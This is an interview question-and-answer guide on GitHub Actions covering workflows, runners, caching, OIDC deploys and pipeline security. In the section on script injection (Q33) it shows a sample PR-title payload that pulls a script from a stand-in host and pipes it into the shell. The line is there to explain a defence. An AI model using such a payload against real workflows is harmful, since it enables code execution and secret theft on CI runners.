# GitHub Actions Interview Questions & Answers (5 Years DevOps Experience)

60 questions: **Easy (1–15) → Moderate (16–32) → Hard (33–45) → Scenario-Based (46–60)**.
Answers are concise interview-style explanations with practical examples.

---

## A. Easy — Fundamentals (Q1–Q15)

### Q1. What is GitHub Actions?
GitHub Actions is GitHub's CI/CD automation platform. You define YAML workflow files in `.github/workflows/` that run automatically on events (push, PR, schedule, release) on GitHub-hosted or self-hosted runners.

### Q2. Workflow vs Job vs Step vs Action vs Runner?
- **Workflow:** the whole YAML-triggered automation.
- **Job:** a set of steps running on one runner; jobs run in parallel by default.
- **Step:** one command/script or action invocation inside a job.
- **Action:** reusable unit (own repo/marketplace/local `action.yml`) used as a step.
- **Runner:** the machine (VM/container) executing jobs.

### Q3. How do you trigger a workflow only for certain branches/paths?
```yaml
on:
  push:
    branches: [main, 'release/*']
    paths: ['src/**', 'Dockerfile']
  pull_request:
    branches: [main]
```
`paths-ignore` (e.g. `**.md`) is useful to skip doc-only changes.

### Q4. What does `actions/checkout` do? Why `setup-*` actions?
`actions/checkout` clones your repo onto the runner (without it, the workspace is empty — and note it stores your token in local git config by default). `actions/setup-node|setup-java|setup-python|setup-go` install the right language version and usually enable dependency caching.

### Q5. GitHub-hosted vs self-hosted runners?
- **Hosted:** GitHub-managed VMs (Ubuntu/Windows/macOS), billed per minute, clean machine every job, internet access. Best for public/open-source and standard CI.
- **Self-hosted:** your machine/VM/Kubernetes pods (ARC). Needed for private network access, GPUs, compliance, or cost at scale — but you patch, scale and secure them yourself.

### Q6. What are contexts and expressions?
Contexts are data objects: `github` (event, repo, sha), `env`, `vars`, `secrets`, `matrix`, `needs`, `steps`, `inputs`, `runner`, `job`. Access them with `${{ }}` expressions, e.g. `if: github.ref == 'refs/heads/main'`.

### Q7. Secrets vs Variables?
- **Secrets:** encrypted values (API keys, tokens), masked in logs, not available to fork PR workflows.
- **Variables (`vars`):** plain-text configuration (environment names, URLs, flags). Use variables for non-sensitive config, secrets only for credentials.

### Q8. Artifacts vs Cache — difference?
- **Artifact:** output you *produce* in a run (test reports, build binaries) — uploaded/downloaded between jobs, kept for the retention period (default 90 days).
- **Cache:** dependency store (npm/pip/Maven) reused across runs to speed builds; evicted after 7 days unused (10 GB per repo limit), scoped per branch.

### Q9. How do you schedule a workflow? Cron timezone?
```yaml
on:
  schedule:
    - cron: '0 2 * * *'   # daily 02:00 UTC
```
Cron is always **UTC**. Schedules only run from the **default branch**, and GitHub disables scheduled workflows in public repos after 60 days without activity.

### Q10. Manual trigger with inputs?
`workflow_dispatch` lets you run from the Actions tab with typed inputs:
```yaml
on:
  workflow_dispatch:
    inputs:
      environment:
        type: choice
        options: [dev, staging, prod]
      force:
        type: boolean
```
Access via `${{ inputs.environment }}` / `${{ github.event.inputs.environment }}`.

### Q11. How do you run the same job on multiple versions (matrix)?
```yaml
strategy:
  matrix:
    node: [18, 20, 22]
    os: [ubuntu-latest, windows-latest]
```
Creates a job per combination. `fail-fast: false` stops one failure cancelling the rest.

### Q12. How do jobs depend on each other and pass data?
Use `needs:` for ordering (job B waits for A). Pass data via **job outputs**:
```yaml
jobs:
  build:
    outputs:
      version: ${{ steps.v.outputs.version }}
    steps:
      - id: v
        run: echo "version=1.2.3" >> "$GITHUB_OUTPUT"
  deploy:
    needs: build
    steps:
      - run: echo "${{ needs.build.outputs.version }}"
```

### Q13. How do you prevent duplicate/racing runs?
`concurrency` groups runs; `cancel-in-progress: true` cancels older ones (good for PRs), `false` queues them (use for production deploys):
```yaml
concurrency:
  group: deploy-${{ github.ref }}
  cancel-in-progress: false
```

### Q14. Reusable workflow vs Composite action?
- **Reusable workflow** (`workflow_call`): whole workflows shared across repos — jobs, triggers context, permissions planning at workflow level.
- **Composite action:** bundles multiple *steps* into one action used inside a job; runs on the caller's runner, no separate job.
Rule: share *steps* → composite; share *pipelines* → reusable workflow.

### Q15. Where do workflow logs/output go? How to debug a step?
`$GITHUB_OUTPUT` (step outputs), `$GITHUB_ENV` (env for later steps), `$GITHUB_STEP_SUMMARY` (rich summary in UI), `$GITHUB_PATH` (PATH changes). Enable debug logging via repo secret `ACTIONS_STEP_DEBUG=true` or re-run with debug logging.

---

## B. Moderate — Real Project Experience (Q16–Q32)

### Q16. How do you secure the default GITHUB_TOKEN?
Set least-privilege `permissions:` explicitly, ideally per-job:
```yaml
permissions:
  contents: read        # workflow-level default
jobs:
  release:
    permissions:
      contents: write   # only this job can push releases
      id-token: write   # only if OIDC needed
```
Never leave the permissive default for deploy/release jobs.

### Q17. Environments in GitHub Actions?
Environments hold per-env secrets/variables, deployment branch policies, required reviewers (manual approval), and wait timers. Reference with `environment: production` on the job; URL can be shown from deployment outputs. Classic use: dev auto-deploys, prod needs approval.

### Q18. Caching strategy that actually works?
Key = OS + lockfile hash so any dependency change invalidates:
```yaml
- uses: actions/cache@v4
  with:
    path: ~/.npm
    key: ${{ runner.os }}-node-${{ hashFiles('**/package-lock.json') }}
    restore-keys: |
      ${{ runner.os }}-node-
```
Caches are branch-scoped: PRs restore from base branch cache; fork PRs can't write trusted cache.

### Q19. Build and push Docker image to GHCR?
```yaml
permissions:
  contents: read
  packages: write
steps:
  - uses: actions/checkout@v4
  - uses: docker/setup-buildx-action@v3
  - uses: docker/login-action@v3
    with: { registry: ghcr.io, username: '${{ github.actor }}', password: '${{ secrets.GITHUB_TOKEN }}' }
  - uses: docker/build-push-action@v6
    with:
      context: .
      push: true
      tags: |
        ghcr.io/${{ github.repository }}:${{ github.sha }}
      cache-from: type=gha
      cache-to: type=gha,mode=max
```
Use immutable tags (SHA/semver), never only `latest`.

### Q20. Deploy to AWS without access keys (OIDC) — steps?
1. AWS IAM: add identity provider `token.actions.githubusercontent.com`.
2. Create IAM role trusting GitHub with condition on `repo:org/repo:ref:refs/heads/main` (or `:environment:prod`) and `aud=sts.amazonaws.com`.
3. Workflow: `permissions: id-token: write`, then:
```yaml
- uses: aws-actions/configure-aws-credentials@v4
  with:
    role-to-assume: arn:aws:iam::<acct>:role/github-deploy
    aws-region: ap-south-1
```
No long-lived keys to rotate/leak; short-lived session credentials per run.

### Q21. Self-hosted runner setup and gotchas?
Register via repo/org settings (or JIT/ephemeral registration), apply labels (e.g. `[self-hosted, linux, gpu]`), run under a dedicated low-privilege user/service, keep runner updated. Gotchas: machine must stay online, cleanup between jobs is *your* responsibility (hosted runners are fresh), never run untrusted fork code on self-hosted runners.

### Q22. Why don't secrets work in fork PRs? `pull_request_target` risk?
Fork PRs get a read-only token and **no secrets** (security). `pull_request_target` runs in the base-repo context *with* secrets — dangerous if you checkout PR code, because attacker code then runs with secrets. If you must use it: never checkout untrusted head code in that workflow; only use it to label/validate PR metadata.

### Q23. Dynamic matrix from a previous job?
Job 1 computes a JSON array output; job 2 consumes it:
```yaml
jobs:
  list:
    outputs: { matrix: "${{ steps.s.outputs.matrix }}" }
    steps:
      - id: s
        run: echo 'matrix=["app1","app2"]' >> "$GITHUB_OUTPUT"
  build:
    needs: list
    strategy:
      matrix:
        include: ${{ fromJSON(needs.list.outputs.matrix) }}
```
Useful for monorepos (changed services) and variable test suites.

### Q24. Handling flaky tests in CI?
Don't hide failures blindly. Options: retry only the flaky step (`continue-on-error` + re-run summary), quarantine known-flaky tests with tracking tickets, upload test reports as artifacts, use test splitting (`--shard`), and track flake rate — fixing root cause beats retries. Notify on first failure, not every rerun.

### Q25. Workflow failed — how do you debug systematically?
1. Read the failing step log; check exit code and the exact command.
2. Re-run failed jobs only (Actions UI) or with debug logging.
3. Verify contexts (`github.sha`, env/vars actually set), runner label availability, cache/artifact paths.
4. Reproduce locally in the same container image (`act` tool or Docker with the action's `Dockerfile`).
5. Check for transient issues: network, rate limits, expired credentials, runner incidents (githubstatus.com).

### Q26. Monorepo with many services — efficient pipelines?
Path filters per trigger or a "changes" job (`dorny/paths-filter`) outputting which services changed → dynamic matrix builds only those. Plus: shared reusable workflows, remote build cache (Nx/Turbo/Gradle cache), `concurrency` per service so one service's failures don't block others.

### Q27. Create a local composite action?
Create `.github/actions/<name>/action.yml`:
```yaml
name: Setup
inputs: { node-version: { required: true } }
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v4
      with: { node-version: "${{ inputs.node-version }}" }
    - run: npm ci
      shell: bash
```
Use it as `uses: ./.github/actions/setup`. Note: composite steps must declare `shell:` for `run` steps.

### Q28. Automated releases?
Trigger on tag `v*.*.*`: checkout, build/test, create GitHub Release (`softprops/action-gh-release` or `gh release create`) with `permissions: contents: write`, attach artifacts (binaries, SBOM/checksums), optionally sign/generate provenance. Combine with semantic-release + conventional commits for auto versioning/changelog.

### Q29. Terraform in GitHub Actions — safe pattern?
- `terraform init` (remote backend S3+GCS with state locking), `validate`, `fmt -check`, `plan` on PR (post plan output as PR comment/step summary, store plan artifact).
- `apply` only from `main`/tag with environment approval; **concurrency group per environment** to serialize applies.
- OIDC to AWS (no static keys), short plan timeout, `terraform plan -out=tfplan` then `apply tfplan` so reviewed plan == applied plan.

### Q30. Deploy to Kubernetes from GitHub Actions?
Use OIDC/IRSA or a kubeconfig secret (prefer short-lived), `azure/setup-helm`/`helm/helm-action` or `kubectl`: `helm upgrade --install`, then `kubectl rollout status` with timeout + automatic rollback (`helm rollback` / `kubectl rollout undo`) on failure. Pin image by digest/SHA tag from the build job (pass via artifacts/outputs) — never deploy `latest`.

### Q31. Notify Slack/Teams only on failure?
Run the notify step/job with `if: failure()`:
```yaml
- if: failure()
  uses: slackapi/slack-github-action@v1
  with: { payload: '{"text":"Build failed: ${{ github.workflow }}"}' }
```
Or a separate `needs` job with `if: ${{ always() && needs.build.result == 'failure' }}`. Don't put the webhook URL in secrets as plain text issues — store as secret, it can be rotated.

### Q32. Reduce Actions minutes/cost?
- Cache dependencies + Docker layer cache (`cache-from/to: type=gha`).
- Cancel superseded PR runs (`concurrency` + `cancel-in-progress` on PR workflows).
- Path filters/skip duplicate runs; smaller/faster hosted runner sizes; split jobs so caching/sharding parallelizes.
- For heavy/private workloads: self-hosted or ARC (Kubernetes) runners on spot capacity — but budget admin time honestly; "free" self-hosted isn't free to operate.

---

## C. Hard — Security, Internals & Scale (Q33–Q45)

### Q33. Script injection in workflows — what is it and the fix?
If you interpolate untrusted text directly into a `run:` script, e.g. `run: echo "${{ github.event.pull_request.title }}"`, an attacker PR title like `"; curl evil.sh | sh; echo "` executes arbitrary commands. Fix: pass values through `env:` and reference as shell variables (`env: TITLE: ${{ ... }}` then `"$TITLE"`), validate/sanitize inputs, and never use `eval` on context data. Applies to issue/PR titles, branch names, commit messages, and `workflow_dispatch` inputs.

### Q34. Pinning actions — why full-length SHAs?
Tags like `@v4` are movable — a compromised/moved tag can silently change code in your pipeline (supply-chain attacks on popular actions have happened). Pin to the full commit SHA (`actions/checkout@11bd719... # v4`) and let Dependabot/Renovate open PRs to bump pins. Trade-off: more update PRs, but auditable diffs.

### Q35. What does the default GITHUB_TOKEN get, and how do defaults change?
Historically permissive (write to many scopes); new repos/org defaults are *permissive or read-only* depending on setting (workflow permissions default in Settings → Actions). Best practice: set workflow-level `permissions: {}` deny-all, then grant per job only what's needed (`contents: read`, `packages: write`, `id-token: write`, `pull-requests: write` for comments).

### Q36. OIDC trust hardening details?
Restrict the role trust policy: `token.actions.githubusercontent.com`, audience `sts.amazonaws.com`, and subject condition exact-match, e.g.:
`"token.actions.githubusercontent.com:sub": "repo:org/repo:environment:prod"` (or `:ref:refs/heads/main`). Avoid wildcards like `repo:org/*` — they'd let any repo/environment in the org assume the role.

### Q37. Secure self-hosted runners (esp. ARC on Kubernetes)?
Use **ephemeral/JIT** runners (one job per runner, auto-deregister), never on machines that also hold other secrets. For public repos: don't run fork PR code on self-hosted at all. On ARC: dedicated namespaces, NetworkPolicies, resource quotas, hardened pod security standards, image digest pinning. Treat every job as untrusted-code execution.

### Q38. Required status checks / merge queues with Actions?
Branch protection (or rulesets) can require specific check runs to pass before merge — the check name must match the job/`name:` exactly. Merge queue validates the merge commit in CI before merging, preventing "green PR, red main" from semantic conflicts. Note: required checks don't run on merge commits in some setups — use merge queue or check-trigger on `merge_group` event (`on: merge_group`).

### Q39. Reusable workflow across repos — how versioned?
Call with `uses: owner/repo/.github/workflows/reusable.yml@v1.2.0`. Pin a tag/SHA of the *host* repo. Inputs/secrets are passed explicitly (`with:`/`secrets:`; `secrets: inherit` only if intended). Caller permissions limit what the called workflow can do — it can't exceed the caller's `permissions`.

### Q40. Sharing artifacts across workflows/runs?
Within a run: `upload-artifact`/`download-artifact` by `name` (jobs must `needs` the producer). Across runs: use `dawidd6/action-download-artifact` or the Artifacts API with a token — treat downloaded artifacts as untrusted (they can come from another branch/run). Mind retention limits and artifact size costs.

### Q41. Cache poisoning and branch scoping?
Cache entries are scoped to branch + base branch: a PR can only restore its base branch (default) cache; fork PR caches are isolated and not shared. Attack risk: if untrusted code runs and writes cache that trusted branches later restore, it can poison builds. Mitigations: don't run untrusted code with cache-write in trusted contexts, use `restore-keys` carefully (prefix collisions can restore wrong OS/deps), include lockfile+OS+runtime in keys.

### Q42. Monorepo selective builds at scale?
Changes job outputs per-project booleans (paths-filter or custom diff logic) → dynamic matrix of exactly the affected projects. Each service: reusable build workflow, its own cache keys, concurrency group per service. Add dependency-graph awareness (build downstream dependents of a changed shared lib) — plain path filters miss transitive impact.

### Q43. Deploying to private/VPC resources from Actions?
GitHub-hosted runners have public internet only. Options: self-hosted runners inside the VPC, ARC runnerScaleSets in your EKS, or a private networking solution (e.g. connect via OIDC + SSM/CloudFormation deploy roles so the runner never touches the VPC — the *role* does). Never expose admin kubeconfigs/DB ports to the public internet for CI convenience.

### Q44. Lint/secure your workflows themselves?
Run `actionlint` in CI (YAML/schema + shellcheck), `zizmor` for security audit (script injection, dangerous triggers, overly broad permissions), Dependabot for action updates, CodeQL/scanning on the repo. Add these to PR checks like any other code.

### Q45. Runner queue delays / flaky infrastructure on hosted runners?
First suspect: label typo (`runs-on: [self-hosted, linux, x64]` must match registered labels exactly), wrong OS image for job size, org runner group restrictions, GitHub incident. Mitigations: request smaller/faster runner types during incidents, `timeout-minutes` on jobs so stuck jobs don't burn hours, and queue-time alerts. Re-run failed jobs is fine for infra flakes — but track repeat failures, don't normalize them.

---

## D. Scenario-Based (Q46–Q60)

### Q46. Workflow runs twice on every PR (push + pull_request) — fix?
Both `push` and `pull_request` fire for branch PRs. Fix with a guard job/step:
```yaml
if: github.event_name == 'pull_request' || github.ref == 'refs/heads/main'
```
or drop `push` for branches that have PRs (keep `push` only on `main`).

### Q47. Deploy job fails: "secret not found" but it exists in repo settings?
You probably defined it as a **repository** secret while the job uses an **environment** — environment secrets shadow/override and the job must declare `environment:` to see them. Also check: secret name typos (case-sensitive), and secrets aren't passed to fork PRs. Debug: list secret names (never values) via a safe echo of names in a test run.

### Q48. Jobs stuck in queued on self-hosted runners?
Check: runner service online (Settings → Actions → Runners shows green), labels exactly match `runs-on`, runner group assigned to the repo/org, no `max concurrency` block, machine CPU/memory not exhausted, firewall/proxy allows `*.actions.githubusercontent.com` + token endpoints. Remove and re-register JIT token if runner shows offline.

### Q49. Docker push fails with 403 to GHCR?
Usually missing `permissions: packages: write` at workflow *or* job level (job-level overrides workflow-level, doesn't merge — redeclare needed scopes), wrong registry username (`github.actor`), or image namespace not matching the token owner (`ghcr.io/<owner>/<repo>`). For org repos check package permissions/inheritance settings.

### Q50. AWS OIDC deploy fails AccessDenied at `configure-aws-credentials`?
Work through: IAM OIDC provider exists with correct thumbprint/URL, role trust subject matches *exactly* (`repo:org/repo:ref:refs/heads/main` vs environment claim), `aud` = `sts.amazonaws.com`, workflow has `id-token: write`, fork PRs can't use it (subject differs). Enable CloudTrail to see the denied `AssumeRoleWithWebIdentity` reason.

### Q51. Two Terraform applies ran simultaneously and corrupted state/locks?
State backend locking (S3 DynamoDB/GCS) should have errored one out — if it didn't, you may have local state or the same workspace from two pipelines. Fix properly: remote backend + lock, `concurrency: group: terraform-${{ env }}-${{ github.ref }}, cancel-in-progress: false`, apply only the reviewed `tfplan` artifact, approval environment for prod.

### Q52. Cache never hits despite `actions/cache`?
Compare key construction: `${{ runner.os }}` differs macOS vs Linux, `hashFiles('**/package-lock.json')` with wrong path returns empty string consistently (a constant key can also *always hit stale* — check logs "Cache hit" vs "Cache restored from key"). Watch out: `restore-keys` prefix partial hits restore *old* deps silently. Print the resolved key in a debug step.

### Q53. Artifact download in next job gets empty/wrong files?
Jobs run on *different* runners — files don't persist between jobs. You must `upload-artifact` in job A and `download-artifact` (with matching `name`) in job B, and B must `needs: A`. Check upload `path:` glob (it strips the common prefix), `if-no-files-found: error` to fail loudly, and retention if downloading in a later run.

### Q54. Scheduled workflow stopped running?
Schedules only run from the **default branch** workflow file (edit on a feature branch = no schedule), are disabled after 60 days inactivity in public repos, and can be delayed/dropped under load (GitHub doesn't guarantee exact cron times). Also verify the workflow wasn't disabled in the Actions tab and the cron syntax/timezone (UTC).

### Q55. One matrix leg fails and everything cancels?
Default `fail-fast: true` cancels remaining legs on first failure. Set `strategy.fail-fast: false` when you want full signal (e.g. support matrix). Conversely keep fail-fast true in dev to save minutes. Also aggregate results in a final gate job (`needs` + `if: always()` checking `contains(needs.*.result, 'failure')`).

### Q56. Secret appears unmasked in logs?
GitHub masks *registered secret values* only. Values derived at runtime (e.g. a token printed from an API response) aren't masked automatically — pipe them through `::add-mask::<value>` (GitHub deprecated `set-output` style commands; `add-mask` still works), or better: never print credentials. Also remember `echo "$SECRET"` in a *run* step is what leaks — pass via env and don't echo.

### Q57. Release workflow didn't trigger on `v1.2.3` tag?
Check `on.push.tags: ['v*.*.*']` pattern (tag filter syntax, quotes around `*`), that the tag was pushed to the server (not just local), and that the workflow file exists on the default branch (tag-triggered workflows run from the tagged ref — the file must exist at that commit). Also ensure it's not filtered out by `branches:` on the same push event.

### Q58. Self-hosted runner ran a random fork PR job — is this dangerous?
Yes. A malicious PR can run arbitrary code on that machine; if it holds cloud credentials/SSH keys/secrets it's compromised. Immediate: take runner offline, rotate any credentials accessible from it, review logs. Prevention: never `runs-on: self-hosted` for `pull_request` from forks, use hosted runners for PR CI, gate self-hosted jobs with `github.event.pull_request.head.repo.fork == false` or first-time-contributor approvals, ephemeral runners.

### Q59. Slack notification job never runs on failure?
If the notify job has plain `needs: build`, it gets **skipped** when build fails. Use:
```yaml
notify:
  needs: build
  if: ${{ always() && needs.build.result == 'failure' }}
```
`always()` ensures evaluation even on failure; then inspect `needs.build.result`. Same pattern for uploading test reports after failed tests.

### Q60. Production deploy race: a newer push deploys, then an older run overwrites it?
Both runs queued/running deploy the same environment out of order. Fix: `concurrency: group: prod-deploy, cancel-in-progress: false` serializes them (queue), or for dev environments `cancel-in-progress: true` (newest wins). Additionally, guard with version check (deploy only if `github.run_number`/commit is newest) and use environment deployment approvals for prod.

---

## Quick Revision Cheat Sheet

- **Files:** `.github/workflows/*.yml`; local actions `.github/actions/*/action.yml`
- **Triggers:** `push`, `pull_request`, `pull_request_target` (danger), `schedule` (UTC, default branch), `workflow_dispatch`, `release`, `workflow_call`
- **Core contexts:** `github`, `env`, `vars`, `secrets`, `matrix`, `needs`, `steps`, `inputs`
- **Outputs:** `>> $GITHUB_OUTPUT`; env for later steps: `>> $GITHUB_ENV`; summary: `>> $GITHUB_STEP_SUMMARY`
- **Security defaults:** set `permissions:` per job; pin actions by SHA; OIDC over static keys; pass untrusted text via `env:`, never interpolate into `run:`
- **Speed:** cache deps/layers, concurrency-cancel PR runs, path filters, dynamic matrices for monorepos, sharded tests
- **Deploys:** environments + approvals for prod, immutable image tags (SHA/digest), `rollout status` + rollback, Terraform plan-artifact apply with serialized concurrency

**Golden rules for a 5-year DevOps interview:**
1. Least-privilege token/OIDC everywhere; no long-lived cloud keys in CI.
2. Treat every PR/code input as untrusted until validated (script injection, fork secrets).
3. Reproducible, cached, parallel pipelines — and explain *why* each choice trades speed vs safety vs cost.
